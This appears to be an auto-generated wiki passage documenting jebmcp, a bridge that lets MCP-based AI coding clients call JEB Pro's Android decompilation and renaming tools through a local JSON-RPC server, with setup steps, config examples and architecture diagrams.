# Page: Overview

# Overview

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)

</details>



This document provides a high-level introduction to jebmcp, a bridge system that enables AI-powered development tools to interact with JEB Pro's Android decompilation capabilities through the Model Context Protocol (MCP). For step-by-step installation instructions, see [Quick Start](#1.1). For detailed architectural explanations, see [Architecture Overview](#1.2).

## What is jebmcp

jebmcp is a protocol translation system that connects MCP-compatible AI tools (RooCode, Cline, Cursor) to JEB Pro's Android reverse engineering capabilities. The system exposes 16 tools for APK analysis, decompilation, and refactoring operations through a standardized interface.

The system consists of two primary components:

| Component | Technology | Purpose |
|-----------|-----------|---------|
| **FastMCP Server** | Python 3.11+ | Translates MCP (stdio) to JSON-RPC (HTTP) |
| **JEB Pro Plugin** | Jython 2.7 | Executes analysis operations via JEB APIs |

**Sources:** [README.md:1-132]()

## Problem Statement

AI development assistants require programmatic access to decompilation and reverse engineering tools, but face two key challenges:

1. **Protocol Mismatch**: Modern AI tools use MCP (stdio-based), while JEB Pro uses custom Python plugins
2. **Environment Incompatibility**: MCP libraries require Python 3.11+, but JEB Pro's plugin system uses Jython 2.7

jebmcp solves these problems by acting as a protocol bridge and version translator between incompatible Python environments.

**Sources:** [README.md:1-6]()

## System Components

### FastMCP Server Process

The FastMCP server runs as a standalone Python 3.11+ process, started by client tools via the `uv` package manager.

```mermaid
graph TB
    subgraph "FastMCP Server Process"
        server_py["server.py<br/>(FastMCP instance)"]
        server_gen["server_generated.py<br/>(16 @mcp.tool definitions)"]
        jsonrpc_client["make_jsonrpc_request()<br/>(HTTP POST client)"]
        
        server_py --> server_gen
        server_gen --> jsonrpc_client
    end
    
    client["AI Client<br/>(RooCode/Cline/Cursor)"]
    jeb_plugin["JEB Plugin<br/>(MCP.py)"]
    
    client -->|"stdio MCP"| server_py
    jsonrpc_client -->|"HTTP POST<br/>127.0.0.1:16161"| jeb_plugin
```

**Diagram: FastMCP Server Architecture and Communication**

The server performs three core functions:

1. **Protocol Handling**: Accepts MCP requests via stdio transport
2. **Tool Resolution**: Dynamically loads tool definitions from `server_generated.py`
3. **Request Translation**: Converts MCP calls to JSON-RPC format and forwards to `127.0.0.1:16161/mcp`

**Sources:** [src/jeb_mcp/server.py:1-100](), [src/jeb_mcp/server_generated.py:1-400]()

### JEB Pro Plugin

The JEB Pro plugin (`MCP.py`) runs inside JEB Pro's Jython environment and provides actual reverse engineering functionality.

```mermaid
graph TB
    subgraph "JEB Pro Application"
        gui["JEB GUI"]
        mcp_py["MCP.py<br/>(IScript implementation)"]
        
        subgraph "MCP.py Components"
            http_server["HTTPServer<br/>127.0.0.1:16161"]
            rpc_registry["RPCRegistry<br/>(@jsonrpc decorators)"]
            artifact_mgmt["apk_cached_data<br/>(10-APK cache)"]
            jeb_apis["JEB Core APIs<br/>(IDexUnit, IApkUnit, etc.)"]
        end
        
        gui -->|"run() method"| mcp_py
        mcp_py --> http_server
        http_server --> rpc_registry
        rpc_registry --> artifact_mgmt
        artifact_mgmt --> jeb_apis
    end
    
    apk["APK Files"]
    jeb_apis -->|"load/analyze"| apk
```

**Diagram: JEB Plugin Internal Architecture**

Key responsibilities:

1. **JSON-RPC Server**: Listens on `127.0.0.1:16161/mcp` for incoming requests
2. **Method Dispatch**: Routes requests to appropriate `@jsonrpc` decorated methods
3. **Artifact Management**: Maintains FIFO cache of up to 10 loaded APK artifacts
4. **JEB API Integration**: Calls `IDexUnit`, `IApkUnit`, `DecompilerHelper`, and related JEB APIs

**Sources:** [src/jeb_mcp/MCP.py:1-600]()

## Complete System Architecture

The following diagram shows end-to-end request flow from client to JEB Pro:

```mermaid
sequenceDiagram
    participant Client as "RooCode/Cline/Cursor"
    participant server_py as "server.py<br/>(FastMCP)"
    participant server_gen as "server_generated.py<br/>(@mcp.tool functions)"
    participant make_request as "make_jsonrpc_request()"
    participant MCP_py as "MCP.py<br/>(HTTPServer)"
    participant RPCRegistry as "RPCRegistry.dispatch()"
    participant JEB_APIs as "JEB Core APIs"
    participant APK as "Target APK"
    
    Client->>server_py: "MCP request via stdio"
    server_py->>server_gen: "Resolve @mcp.tool function"
    server_gen->>make_request: "Call with method name + params"
    make_request->>MCP_py: "HTTP POST to 127.0.0.1:16161/mcp<br/>JSON-RPC 2.0 request"
    MCP_py->>RPCRegistry: "dispatch(method, params)"
    RPCRegistry->>RPCRegistry: "Find @jsonrpc method"
    RPCRegistry->>JEB_APIs: "Call JEB APIs<br/>(e.g., DecompilerHelper.decompileMethod)"
    JEB_APIs->>APK: "Load and analyze bytecode"
    APK-->>JEB_APIs: "Return analysis results"
    JEB_APIs-->>RPCRegistry: "Return results"
    RPCRegistry-->>MCP_py: "JSON-RPC response"
    MCP_py-->>make_request: "HTTP 200 with JSON body"
    make_request-->>server_gen: "Return result or raise error"
    server_gen-->>server_py: "Return to FastMCP"
    server_py-->>Client: "MCP response via stdio"
```

**Diagram: Complete Request Flow Through System Components**

**Sources:** [src/jeb_mcp/server.py:1-100](), [src/jeb_mcp/MCP.py:1-600]()

## API Surface

jebmcp exposes 16 tools organized into functional categories:

| Category | Tools | Purpose |
|----------|-------|---------|
| **Connectivity** | `ping`, `check_connection` | Health checks and server availability |
| **Manifest** | `get_manifest` | APK manifest retrieval |
| **Activities** | `get_all_exported_activities`<br/>`get_exported_activities_count`<br/>`get_an_exported_activity_by_index` | Android activity enumeration |
| **Decompilation** | `get_class_decompiled_code`<br/>`get_method_decompiled_code` | Java source code generation |
| **Analysis** | `get_method_callers`<br/>`get_method_overrides`<br/>`get_superclass`<br/>`get_interfaces` | Code flow and hierarchy analysis |
| **Introspection** | `get_class_methods`<br/>`get_class_fields` | Class structure inspection |
| **Refactoring** | `rename_class_name`<br/>`rename_method_name`<br/>`rename_class_field` | Code transformation operations |

All 16 tools are defined in `server_generated.py` using `@mcp.tool` decorators and delegate to corresponding JSON-RPC methods in `MCP.py`.

For complete API documentation, see [API Reference](#4).

**Sources:** [src/jeb_mcp/server_generated.py:1-400](), [README.md:65-102]()

## Technology Stack

```mermaid
graph LR
    subgraph "Client Layer"
        roocode["RooCode"]
        cline["Cline"]
        cursor["Cursor"]
    end
    
    subgraph "FastMCP Layer"
        python311["Python 3.11+"]
        fastmcp["fastmcp >= 0.4.1"]
        uv["uv package manager"]
    end
    
    subgraph "JEB Plugin Layer"
        jython27["Jython 2.7"]
        jeb_pro["JEB Pro Application"]
    end
    
    subgraph "Target Layer"
        apk_files["APK Files"]
    end
    
    roocode --> fastmcp
    cline --> fastmcp
    cursor --> fastmcp
    
    fastmcp --> python311
    fastmcp --> uv
    
    fastmcp -.->|"JSON-RPC HTTP"| jython27
    jython27 --> jeb_pro
    jeb_pro --> apk_files
```

**Diagram: Technology Stack and Dependencies**

### Key Dependencies

| Component | Requirement | Rationale |
|-----------|-------------|-----------|
| Python (FastMCP) | ≥ 3.11 | Required by `fastmcp` library |
| Python (JEB Plugin) | 2.7 / Jython | JEB Pro's plugin environment |
| `fastmcp` | ≥ 0.4.1 | MCP protocol implementation |
| `uv` | Latest | Modern Python package manager |
| JEB Pro | Commercial license | Decompilation engine |

The **dual-Python architecture** is necessary because:
- `fastmcp` requires Python 3.11+ features
- JEB Pro plugins must run in Jython 2.7
- No single Python version can satisfy both requirements

**Sources:** [README.md:10-14](), [jeb-mcp/pyproject.toml:1-20]()

## Client Configuration

Clients start the FastMCP server using `uv` with the following command structure:

```json
{
  "command": "uv",
  "args": ["--directory", "jeb-mcp/src/jeb_mcp", "run", "server.py"]
}
```

Both RooCode and Cline use identical launch configurations with:
- **Timeout**: 1800 seconds (30 minutes)
- **Auto-approval**: All 16 methods pre-approved by default
- **Transport**: stdio-based MCP protocol

For detailed client setup instructions, see [Client Configuration](#5).

**Sources:** [README.md:32-106](), [.roo/mcp.json:1-105](), [sample_cline_mcp_settings.json:1-30]()

## Typical Workflow

A complete analysis workflow involves the following steps:

1. **Start JEB Plugin**: User runs `MCP.py` via JEB GUI (`File→Scripts→Scripts selector...`)
2. **Verify Server**: Plugin logs `[MCP] Server started at http://127.0.0.1:16161`
3. **Connect Client**: AI tool starts FastMCP server via `uv run server.py`
4. **Check Connection**: Client calls `check_connection` to verify both servers are running
5. **Analyze APK**: Client calls decompilation/analysis tools as needed
6. **Refactor**: Client optionally calls rename operations to improve code readability

Example task from RooCode workflow:
```
1. 连接MCP JEB
2. 分析D:\xxx.apk 应用的 Lnet/xxx/MainActivity; 类的功能
3. 根据功能重命名所有方法名小于3个字符的名称
4. 如果调用了其他类的方法，分析相应的类功能，并重命名方法名小于3个字符的名称
5. 输出分析过程
```

For complete examples, see [Use Cases and Examples](#7).

**Sources:** [README.md:119-126]()

## Key Design Decisions

| Decision | Rationale |
|----------|-----------|
| **Dual-server architecture** | Isolates Python 3.11+ (FastMCP) from Jython 2.7 (JEB plugin) |
| **JSON-RPC over HTTP** | JEB plugins cannot implement stdio transport; HTTP is universally supported |
| **Code generation** | `server_generated.py` is auto-generated to maintain consistency between server and plugin |
| **10-APK cache limit** | Prevents memory exhaustion during batch analysis sessions |
| **Localhost-only server** | Security model assumes trusted local environment |
| **Permissive auto-approval** | Reverse engineering workflows require full tool access |

**Sources:** [src/jeb_mcp/server.py:1-100](), [src/jeb_mcp/MCP.py:1-600]()

## Who Should Use This

jebmcp is designed for:

- **Reverse engineers** who want AI assistance with Android APK analysis
- **Security researchers** performing automated vulnerability analysis
- **Developers** using AI tools (RooCode, Cline, Cursor) who need decompilation capabilities
- **Automation engineers** building workflows around JEB Pro's APIs

Prerequisites:
- Active JEB Pro license
- Basic understanding of Android internals and Java bytecode
- Familiarity with AI coding assistants

**Sources:** [README.md:1-132]()

## Related Documentation

- For installation instructions, see [Quick Start](#1.1)
- For detailed architecture explanation, see [Architecture Overview](#1.2)
- For complete tool documentation, see [API Reference](#4)
- For troubleshooting connection issues, see [Troubleshooting](#8)

**Sources:** [README.md:1-132]()

---

# Page: Quick Start

# Quick Start

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [jeb-mcp/pyproject.toml](jeb-mcp/pyproject.toml)

</details>



This guide provides step-by-step instructions for installing and running jebmcp for the first time. It covers both the JEB Pro plugin installation and the FastMCP server setup, culminating in a verified working connection between an AI client and JEB Pro's decompilation capabilities.

For detailed architecture information, see [Architecture Overview](#1.2). For client-specific configuration details, see [RooCode Configuration](#5.1) or [Cline Configuration](#5.2).

---

## Prerequisites

Before installing jebmcp, ensure your environment meets the following requirements:

| Component | Requirement | Purpose |
|-----------|-------------|---------|
| Python | ≥ 3.11 | Required for FastMCP server execution |
| uv package manager | Latest version | Manages Python dependencies and runs server.py |
| JEB Pro | Any version | Provides decompilation engine and hosts MCP.py plugin |
| AI Client | RooCode, Cline, or Cursor | Connects to FastMCP server via MCP protocol |

**Installation of uv:**

Follow the official installation guide at https://docs.astral.sh/uv/getting-started/installation/

Sources: [README.md:10-14]()

---

## System Components Overview

The following diagram illustrates the components you will set up during this quick start guide:

```mermaid
graph TB
    subgraph "Step_1_Setup_Plugin"
        MCP_PY["MCP.py<br/>(Copy to JEB scripts/)"]
        JEB["JEB Pro Application"]
        MCP_PY -->|"loaded by"| JEB
    end
    
    subgraph "Step_2_Start_Plugin"
        SCRIPT_SELECTOR["File → Scripts → MCP.py"]
        JSON_RPC_SERVER["JSON-RPC Server<br/>localhost:16161"]
        SCRIPT_SELECTOR -->|"starts"| JSON_RPC_SERVER
    end
    
    subgraph "Step_3_Configure_Client"
        MCP_JSON[".roo/mcp.json<br/>or<br/>sample_cline_mcp_settings.json"]
        UV_CMD["uv --directory jeb-mcp/src/jeb_mcp run server.py"]
        MCP_JSON -->|"specifies command"| UV_CMD
    end
    
    subgraph "Step_4_Verify"
        CLIENT["AI Client<br/>(RooCode/Cline/Cursor)"]
        FASTMCP["FastMCP Server<br/>(server.py)"]
        CLIENT -->|"stdio MCP"| FASTMCP
        FASTMCP -->|"HTTP JSON-RPC"| JSON_RPC_SERVER
    end
    
    style MCP_PY fill:#ffe1e1
    style JSON_RPC_SERVER fill:#fff4e1
    style FASTMCP fill:#e1f5ff
    style CLIENT fill:#e1ffe1
```

Sources: [README.md:1-132]()

---

## Installation Steps

### Step 1: Copy the JEB Plugin

The `MCP.py` file must be placed in JEB Pro's scripts directory to be discoverable by JEB's script loader.

**Action:**
1. Locate your JEB Pro installation directory (typically `$JEB_INSTALLATION_DIR`)
2. Navigate to the `scripts` subdirectory
3. Copy `src/jeb_mcp/MCP.py` from this repository to `$JEB_INSTALLATION_DIR/scripts/MCP.py`

**Directory Structure:**
```
$JEB_INSTALLATION_DIR/
├── scripts/
│   ├── MCP.py          ← Copy here
│   └── [other scripts]
├── jython.jar
└── [other JEB files]
```

**Important:** The `jython.jar` file must be present in the JEB installation directory, as the plugin runs in JEB's Jython 2.7 environment.

Sources: [README.md:16-17]()

---

### Step 2: Start the JEB Plugin

The MCP.py plugin must be manually started within JEB Pro to launch the JSON-RPC server.

**Action:**
1. Open JEB Pro
2. Load any APK file or start with a blank workspace
3. Navigate to **File → Scripts → Scripts selector...**
4. Select `MCP.py` from the list
5. Click **Run**

**Expected Output in JEB Logger Window:**

```bash
[MCP] Plugin loaded
[MCP] Plugin running
[MCP] Server started at http://127.0.0.1:16161
```

If you see these three log lines, the JSON-RPC server is successfully running on port 16161.

**Troubleshooting:**
- If port 16161 is already in use, the plugin will fail to start. See [Connection Issues](#8.1) for resolution.
- If the script selector does not show `MCP.py`, verify the file was copied to the correct `scripts` directory.

Sources: [README.md:17-22](), [README.md:110-117]()

---

### Step 3: Configure Your AI Client

The AI client needs to know how to launch the FastMCP server. This configuration differs slightly between clients but uses the same underlying command structure.

#### Repository Structure

Before configuring, verify your repository structure matches this layout:

```
project-root/
├── .roo/                          ← Created by RooCode
│   └── mcp.json                   ← RooCode configuration
├── jeb-mcp/
│   ├── pyproject.toml
│   ├── src/
│   │   └── jeb_mcp/
│   │       ├── MCP.py             ← Plugin (copied to JEB)
│   │       ├── server.py          ← FastMCP server entry point
│   │       └── server_generated.py ← 16 tool definitions
│   └── uv.lock
└── sample_cline_mcp_settings.json ← Cline configuration example
```

Sources: [README.md:34-48]()

#### Minimal Configuration (RooCode Example)

Create or edit `.roo/mcp.json` in your project root:

```json
{
  "mcpServers": {
    "jeb": {
      "command": "uv",
      "args": ["--directory", "jeb-mcp/src/jeb_mcp", "run", "server.py"],
      "timeout": 1800,
      "disabled": false,
      "autoApprove": [
        "ping",
        "check_connection",
        "get_manifest",
        "get_class_decompiled_code",
        "get_method_decompiled_code"
      ]
    }
  }
}
```

**Key Configuration Fields:**

| Field | Value | Purpose |
|-------|-------|---------|
| `command` | `"uv"` | Launches uv package manager |
| `args[0]` | `"--directory"` | Specifies working directory for uv |
| `args[1]` | `"jeb-mcp/src/jeb_mcp"` | Path containing server.py and pyproject.toml |
| `args[2]` | `"run"` | uv subcommand to execute script |
| `args[3]` | `"server.py"` | FastMCP server entry point |
| `timeout` | `1800` | 30-minute timeout for long operations |
| `autoApprove` | `[...]` | Methods that don't require user confirmation |

The full production configuration includes all 16 available tools in `autoApprove` and `alwaysAllow` lists. See [Configuration Schema Reference](#5.3) for complete field documentation.

Sources: [README.md:55-106]()

---

### Step 4: Verify the Connection

After completing the setup, verify that all components communicate correctly.

#### Connection Flow Diagram

```mermaid
sequenceDiagram
    participant User
    participant Client as "AI Client<br/>(RooCode/Cline/Cursor)"
    participant FMCP as "FastMCP Server<br/>(server.py:stdio)"
    participant JSONRPC as "JSON-RPC Server<br/>(MCP.py:16161)"
    participant JEB as "JEB Pro APIs"
    
    User->>Client: "Request: Connect to JEB and check connection"
    Client->>FMCP: "Launch via uv command"
    activate FMCP
    
    Client->>FMCP: "MCP call: check_connection()"
    FMCP->>FMCP: "Load tool from server_generated.py"
    FMCP->>JSONRPC: "POST http://127.0.0.1:16161/mcp<br/>JSON-RPC: ping"
    activate JSONRPC
    
    JSONRPC->>JEB: "Verify JEB APIs accessible"
    JEB-->>JSONRPC: "APIs available"
    
    JSONRPC-->>FMCP: "Response: {result: 'JEB MCP Plugin is running'}"
    deactivate JSONRPC
    
    FMCP-->>Client: "MCP Response: Connection verified"
    deactivate FMCP
    
    Client-->>User: "Display: JEB connection successful"
```

Sources: [README.md:119-126]()

#### Testing Commands

Issue the following command in your AI client:

**For RooCode/Cline:**
```
Connect to JEB and verify the connection
```

**Expected Response:**
The client should display a message indicating successful connection, such as:
```
✓ Connected to JEB MCP server
✓ Ping successful: JEB MCP Plugin is running
```

**For Testing with an APK:**
```
Connect to JEB and analyze the manifest of /path/to/your.apk
```

This command tests both connection and actual JEB functionality by invoking the `get_manifest` tool.

Sources: [README.md:119-126]()

---

## Verification Checklist

Use this checklist to confirm successful installation:

| Component | Verification Method | Expected Result |
|-----------|---------------------|-----------------|
| JEB Plugin | Check JEB logger window | `[MCP] Server started at http://127.0.0.1:16161` |
| FastMCP Server | AI client starts server | Server launches without errors |
| MCP Protocol | Call `check_connection` | Returns "JEB MCP Plugin is running" |
| JSON-RPC Transport | Call `ping` | Returns success response |
| JEB Integration | Call `get_manifest` with APK | Returns AndroidManifest.xml content |

---

## Minimal Working Example

The following diagram shows a complete working setup with all components active:

```mermaid
graph TB
    subgraph "Working_System"
        JEB_WINDOW["JEB Pro Window<br/>Logger shows: [MCP] Server started"]
        
        CLIENT_WINDOW["AI Client Window<br/>(e.g., VS Code with RooCode)"]
        
        CONFIG["Configuration File<br/>.roo/mcp.json<br/>command: uv<br/>args: [--directory, jeb-mcp/src/jeb_mcp, run, server.py]"]
        
        PLUGIN["MCP.py Plugin<br/>Location: $JEB/scripts/MCP.py<br/>Status: Running<br/>Port: 16161"]
        
        SERVER["server.py Process<br/>PID: [auto-assigned]<br/>Transport: stdio<br/>Target: localhost:16161"]
    end
    
    JEB_WINDOW -->|"hosts"| PLUGIN
    CLIENT_WINDOW -->|"reads"| CONFIG
    CLIENT_WINDOW -->|"launches"| SERVER
    CONFIG -->|"specifies"| SERVER
    SERVER -->|"connects to"| PLUGIN
    
    style JEB_WINDOW fill:#ffe1e1
    style PLUGIN fill:#fff4e1
    style SERVER fill:#e1f5ff
    style CLIENT_WINDOW fill:#e1ffe1
```

Sources: [README.md:1-132]()

---

## Next Steps

After completing this quick start guide:

1. **Explore Available Tools**: Review the full API reference to understand all 16 available methods. See [API Reference](#4) for complete documentation.

2. **Configure Permissions**: Customize the `autoApprove` and `alwaysAllow` lists for your security requirements. See [Permission Model](#5.4).

3. **Run Example Workflows**: Try the Chinese-language refactoring example from the README or explore [Use Cases and Examples](#7).

4. **Understand Architecture**: Learn about the dual-server design and protocol translation. See [Architecture Overview](#1.2).

5. **Troubleshoot Issues**: If you encounter problems, consult [Troubleshooting](#8) for common solutions.

---

## Common First-Time Issues

**Issue: "Cannot connect to JEB"**
- Verify the JEB plugin is running (check logger for `[MCP] Server started`)
- Confirm port 16161 is not blocked by firewall
- See [Connection Issues](#8.1)

**Issue: "MCP.py not visible in script selector"**
- Verify file was copied to the correct `scripts` directory
- Restart JEB Pro to refresh the script list
- See [Plugin Loading Errors](#8.2)

**Issue: "uv: command not found"**
- Install uv package manager using the official guide
- Verify installation with `uv --version` in terminal
- Update your PATH environment variable if necessary

Sources: [README.md:1-132]()

---

# Page: Architecture Overview

# Architecture Overview

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)
- [jeb-mcp/src/jeb_mcp/server.py](jeb-mcp/src/jeb_mcp/server.py)

</details>



## Purpose and Scope

This document explains the architectural design of jebmcp, specifically focusing on:
- The dual-server architecture and why two separate processes are required
- How MCP protocol (stdio-based) is translated to JSON-RPC (HTTP-based)
- The technology stack constraints that necessitate using both Python 3.11+ and Jython 2.7

For step-by-step setup instructions, see [Quick Start](#1.1). For detailed API documentation, see [API Reference](#4). For client configuration, see [Client Configuration](#5).

**Sources:** [README.md:1-132](), [jeb-mcp/src/jeb_mcp/server.py:1-92](), [jeb-mcp/src/jeb_mcp/MCP.py:1-830]()

---

## Three-Tier Bridge Architecture

The jebmcp system implements a **bridge architecture** with three distinct tiers that enable AI-powered tools to communicate with JEB Pro's decompilation engine.

### System-Level Architecture

```mermaid
graph TB
    subgraph ClientTier["Client Tier (External Process)"]
        RooCode["RooCode<br/>(VSCode Extension)"]
        Cline["Cline<br/>(AI Assistant)"]
        Cursor["Cursor<br/>(AI Editor)"]
    end
    
    subgraph TranslationTier["Translation Tier (Python 3.11+ Process)"]
        direction TB
        FastMCP["FastMCP Instance"]
        ServerPy["server.py"]
        GenPy["server_generated.py"]
        JsonRpcClient["make_jsonrpc_request()"]
        
        FastMCP --> ServerPy
        ServerPy --> GenPy
        GenPy --> JsonRpcClient
    end
    
    subgraph AnalysisTier["Analysis Tier (JEB Pro Process)"]
        direction TB
        JebGui["JEB Pro GUI"]
        McpPlugin["MCP.py<br/>(IScript)"]
        JsonRpcServer["JSONRPCRequestHandler"]
        JebApis["JEB Core APIs"]
        
        JebGui --> McpPlugin
        McpPlugin --> JsonRpcServer
        JsonRpcServer --> McpPlugin
        McpPlugin --> JebApis
    end
    
    RooCode -->|"stdio<br/>(MCP Protocol)"| FastMCP
    Cline -->|"stdio<br/>(MCP Protocol)"| FastMCP
    Cursor -->|"stdio<br/>(MCP Protocol)"| FastMCP
    
    JsonRpcClient -->|"HTTP POST<br/>localhost:16161/mcp<br/>(JSON-RPC 2.0)"| JsonRpcServer
    
    JebApis -->|"analyzes"| APK["APK Files"]
```

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:7-10](), [jeb-mcp/src/jeb_mcp/server.py:15-54](), [jeb-mcp/src/jeb_mcp/MCP.py:163-256](), [jeb-mcp/src/jeb_mcp/MCP.py:259-320]()

---

## Component Breakdown

### Translation Tier: FastMCP Server Process

The translation tier runs as a standalone Python 3.11+ process started via the `uv` command. This process is **stateless** and can be restarted independently of JEB Pro.

| Component | File | Purpose |
|-----------|------|---------|
| FastMCP Instance | [server.py:10]() | MCP protocol handler, stdio transport |
| JSON-RPC Client | [server.py:15-54]() | HTTP client for JEB plugin communication |
| Tool Registry | [server_generated.py]() | 16 `@mcp.tool()` decorated functions |

#### Key Responsibilities

1. **Protocol Translation**: Converts MCP JSON messages (received via stdio) into JSON-RPC 2.0 requests
2. **Connection Management**: Provides `check_connection()` tool to verify JEB plugin availability
3. **Dynamic Tool Loading**: Executes [server_generated.py:79]() to register all MCP tools at startup

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:1-92]()

---

### Analysis Tier: JEB Plugin Process

The analysis tier runs inside JEB Pro's Jython 2.7 environment as a Python script that implements the `IScript` interface. This process is **stateful** and maintains a cache of loaded APK artifacts.

```mermaid
graph TB
    subgraph JebProcess["JEB Pro Application Process"]
        direction TB
        
        McpClass["MCP class<br/>(implements IScript)"]
        ServerClass["Server class"]
        HttpServerInstance["MCPHTTPServer instance<br/>(localhost:16161)"]
        RequestHandler["JSONRPCRequestHandler"]
        RpcRegistry["RPCRegistry<br/>(dispatch methods)"]
        JsonRpcMethods["@jsonrpc decorated functions<br/>(ping, get_manifest, etc.)"]
        ArtifactQueue["artifactQueue<br/>(FIFO, max 10 APKs)"]
        JebCoreApis["JEB Core APIs<br/>(DecompilerHelper, IDexUnit, etc.)"]
        
        McpClass -->|"contains"| ServerClass
        ServerClass -->|"creates daemon thread"| HttpServerInstance
        HttpServerInstance -->|"handles POST /mcp"| RequestHandler
        RequestHandler -->|"dispatches to"| RpcRegistry
        RpcRegistry -->|"invokes"| JsonRpcMethods
        JsonRpcMethods -->|"manages"| ArtifactQueue
        JsonRpcMethods -->|"calls"| JebCoreApis
    end
```

| Component | Location | Purpose |
|-----------|----------|---------|
| `MCP` class | [MCP.py:817-830]() | IScript implementation, lifecycle management |
| `Server` class | [MCP.py:263-320]() | HTTP server lifecycle, thread management |
| `MCPHTTPServer` | [MCP.py:259-261]() | HTTP server subclass |
| `JSONRPCRequestHandler` | [MCP.py:163-256]() | JSON-RPC request handler |
| `RPCRegistry` | [MCP.py:91-151]() | Method dispatch, parameter validation |
| `@jsonrpc` functions | [MCP.py:327-812]() | 16 analysis operations |
| `artifactQueue` | [MCP.py:334-353]() | FIFO cache (max 10 APKs) |

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:1-830]()

---

## Communication Flow

### Request-Response Cycle

```mermaid
sequenceDiagram
    participant Client as "AI Client<br/>(RooCode/Cline/Cursor)"
    participant Stdio as "stdio transport"
    participant FastMCP as "FastMCP server.py"
    participant HTTP as "HTTP Connection<br/>localhost:16161"
    participant Handler as "JSONRPCRequestHandler"
    participant Registry as "RPCRegistry"
    participant Method as "@jsonrpc method"
    participant JEB as "JEB Core APIs"
    
    Client->>Stdio: MCP tool call JSON
    Stdio->>FastMCP: deserialize
    FastMCP->>FastMCP: lookup tool in server_generated.py
    FastMCP->>HTTP: POST /mcp<br/>{"jsonrpc":"2.0","method":"...","params":[...]}
    HTTP->>Handler: do_POST()
    Handler->>Handler: parse JSON request
    Handler->>Registry: dispatch(method, params)
    Registry->>Registry: validate parameters
    Registry->>Method: invoke with typed params
    Method->>JEB: call JEB API
    JEB-->>Method: return data
    Method-->>Registry: return result
    Registry-->>Handler: return result
    Handler->>HTTP: {"jsonrpc":"2.0","result":"..."}
    HTTP->>FastMCP: HTTP response
    FastMCP->>Stdio: serialize MCP response
    Stdio->>Client: MCP tool result
```

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:15-54](), [jeb-mcp/src/jeb_mcp/MCP.py:178-252](), [jeb-mcp/src/jeb_mcp/MCP.py:99-151]()

---

## Technology Stack Rationale

### Dual-Python Architecture

The system requires **two separate Python environments** due to incompatible runtime constraints:

| Environment | Version | Location | Constraint |
|-------------|---------|----------|------------|
| **Modern Python** | ≥3.11 | FastMCP server | Required by `fastmcp` library for MCP protocol support |
| **Jython** | 2.7 | JEB plugin | Required by JEB Pro's plugin system (Jython-based) |

#### Why Two Processes Are Necessary

```mermaid
graph TB
    subgraph Impossible["❌ Single-Process Design (Impossible)"]
        direction TB
        Single["Single Process"]
        FastMCPLib["fastmcp library<br/>(requires Python 3.11+)"]
        JEBPlugin["JEB Plugin System<br/>(requires Jython 2.7)"]
        
        Single -.->|"cannot satisfy both"| FastMCPLib
        Single -.->|"cannot satisfy both"| JEBPlugin
    end
    
    subgraph Actual["✓ Dual-Process Design (Actual)"]
        direction TB
        Process1["Process 1:<br/>FastMCP Server<br/>(Python 3.11+)"]
        Process2["Process 2:<br/>JEB Pro<br/>(Jython 2.7)"]
        
        Process1 -->|"HTTP JSON-RPC"| Process2
    end
```

1. **FastMCP library** requires Python 3.11+ features (typing, async, modern stdlib)
2. **JEB Pro plugin system** runs on Jython 2.7 (Java-based Python implementation)
3. No shared runtime exists that satisfies both constraints
4. Solution: Separate processes communicating via HTTP

**Sources:** [README.md:10-14](), [jeb-mcp/src/jeb_mcp/server.py:7](), [jeb-mcp/src/jeb_mcp/MCP.py:1-2](), [jeb-mcp/src/jeb_mcp/MCP.py:22-78]()

---

## Protocol Translation Mechanism

### MCP to JSON-RPC Translation

The `make_jsonrpc_request()` function in [server.py:15-54]() performs the core protocol translation:

**Input (MCP format):**
```json
{
  "method": "tools/call",
  "params": {
    "name": "get_manifest",
    "arguments": {
      "filepath": "/path/to/app.apk"
    }
  }
}
```

**Output (JSON-RPC 2.0 format):**
```json
{
  "jsonrpc": "2.0",
  "method": "get_manifest",
  "params": ["/path/to/app.apk"],
  "id": 1
}
```

#### Translation Steps

```mermaid
graph LR
    A["MCP Tool Call"] --> B["server_generated.py<br/>@mcp.tool function"]
    B --> C["make_jsonrpc_request()"]
    C --> D["json.dumps()"]
    D --> E["HTTP POST to<br/>localhost:16161/mcp"]
    E --> F["JSONRPCRequestHandler.do_POST()"]
    F --> G["json.loads()"]
    G --> H["RPCRegistry.dispatch()"]
    H --> I["@jsonrpc function"]
```

1. FastMCP receives MCP tool call via stdio
2. Decorated `@mcp.tool()` function invoked in [server_generated.py]()
3. Function calls `make_jsonrpc_request(method, *params)` in [server.py:15-54]()
4. Request serialized to JSON-RPC 2.0 format
5. HTTP POST sent to `http://localhost:16161/mcp`
6. JEB plugin's `JSONRPCRequestHandler.do_POST()` receives request in [MCP.py:178-252]()
7. `RPCRegistry.dispatch()` validates and routes to appropriate `@jsonrpc` method in [MCP.py:99-151]()
8. Response follows reverse path

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:15-54](), [jeb-mcp/src/jeb_mcp/MCP.py:178-252]()

---

## Key Architectural Decisions

### 1. Stateless Frontend, Stateful Backend

| Component | State Management |
|-----------|-----------------|
| FastMCP server | **Stateless** - no persistent data, can restart freely |
| JEB plugin | **Stateful** - maintains `artifactQueue` with loaded APKs |

The `artifactQueue` in [MCP.py:334-353]() implements a FIFO cache with `MAX_OPENED_ARTIFACTS = 10` to prevent memory exhaustion during batch analysis.

```mermaid
graph TB
    subgraph Queue["artifactQueue (FIFO)"]
        direction LR
        A1["APK 1<br/>(oldest)"]
        A2["APK 2"]
        A3["APK 3"]
        A4["..."]
        A10["APK 10<br/>(newest)"]
    end
    
    NewAPK["New APK Load Request"] -->|"queue full?"| Decision{Size >= 10?}
    Decision -->|"Yes"| Unload["Destroy oldest APK<br/>(artifactQueue.pop(0))"]
    Decision -->|"No"| Add["Add to queue"]
    Unload --> Add
    Add --> Queue
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:334-403]()

---

### 2. Code Generation Pattern

The file `server_generated.py` defines all 16 MCP tools. It is dynamically loaded at runtime:

```python
# server.py:76-82
def generate():
    with open(GENERATED_PY, "r", encoding="utf8") as f:
        code = f.read()
